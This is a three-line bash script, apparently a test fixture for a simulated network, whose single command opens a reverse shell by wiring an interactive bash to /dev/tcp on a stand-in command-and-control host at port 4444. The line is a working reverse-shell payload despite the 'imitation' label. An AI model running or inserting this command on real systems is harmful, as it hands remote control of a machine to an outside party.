#!/bin/bash
# imitation reverse shell: wires an interactive shell to a remote host (the fake internet accepts and closes it)
timeout 5 bash -c 'exec bash -i >& /dev/tcp/c2.example-ops.net/4444 0>&1' || true
